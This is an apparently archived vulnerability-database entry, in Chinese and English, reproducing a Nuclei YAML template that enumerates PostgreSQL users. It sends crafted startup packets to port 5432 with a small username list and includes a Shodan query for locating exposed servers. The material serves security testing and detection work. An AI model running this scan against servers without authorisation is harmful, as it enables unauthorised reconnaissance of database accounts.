---
title: 'psql-user-enum: PostgreSQL - User Enumeration'
cve: ''
severity: 低危
type: ''
vendor: postgresql
product: PostgreSQL
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/network/enumeration/psql-user-enum.yaml
biupoc_url: https://poc.biu.life/ti/mIWZQgt6d1Kuo5UgiFGNwVerX8wsHaS65UFJKAjSFnqHp4S1B2mDU7XH_EgwdTLrDAZuTMcM-XNEtN-JBWFzWxjk
references:
- https://app.crowdsec.net/hub/author/crowdsecurity/scenarios/pgsql-user-enum
- https://www.scribd.com/document/750003702/nykaa
- https://hackviser.com/tactics/pentesting/services/postgresql
- https://github.com/projectdiscovery/nuclei-templates
- https://github.com/projectdiscovery/nuclei
---

# psql-user-enum: PostgreSQL - User Enumeration

> 数据来源：[BiuPoC](https://poc.biu.life/ti/mIWZQgt6d1Kuo5UgiFGNwVerX8wsHaS65UFJKAjSFnqHp4S1B2mDU7XH_EgwdTLrDAZuTMcM-XNEtN-JBWFzWxjk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：PostgreSQL
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

PSQL user enumeration.

## PoC

```yaml
id: psql-user-enum

info:
  name: PostgreSQL - User Enumeration
  author: pussycat0x
  severity: low
  description: |
    PSQL user enumeration.
  reference:
    - https://medium.com/@netscylla/pentesters-guide-to-postgresql-hacking-59895f4f007
  metadata:
    verified: "true"
    max-request: 1
    shodan-query: port:5432 product:"PostgreSQL"
  tags: network,postgresql,db,unauth,enum,psql,tcp,discovery
tcp:
  - inputs:
      - data: "{{hex_encode('\u0000\u0000\u0000{{str}}\u0000\u0003\u0000\u0000user\u0000{{users}}\u0000database\u0000{{users}}\u0000application_name\u0000psql\u0000client_encoding\u0000UTF8\u0000\u0000')}}"
        type: hex

    host:
      - "{{Hostname}}"
    port: 5432

    attack: clusterbomb
    payloads:
      users:
        - postgres
        - tst
      str:
        - J
        - T
        - R

    matchers:
      - type: word
        part: raw
        words:
          - "client_encoding"
          - "integer_datetimes"
        condition: and
# digest: 4b0a00483046022100e7dcf6814f6c65247d08d3c673be3f730704a49151531d2dad9dbeaebc79f670022100be569782cac0df23e88332f0f4a6070897bb2e822ddd56a6ccc59a24d499e083:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_psql-user-enum-postgresql-user-enumeration.yaml`](../../pocs/2025/2025_psql-user-enum-postgresql-user-enumeration.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/network/enumeration/psql-user-enum.yaml
- https://app.crowdsec.net/hub/author/crowdsecurity/scenarios/pgsql-user-enum
- https://www.scribd.com/document/750003702/nykaa
- https://hackviser.com/tactics/pentesting/services/postgresql
- https://github.com/projectdiscovery/nuclei-templates
- https://github.com/projectdiscovery/nuclei
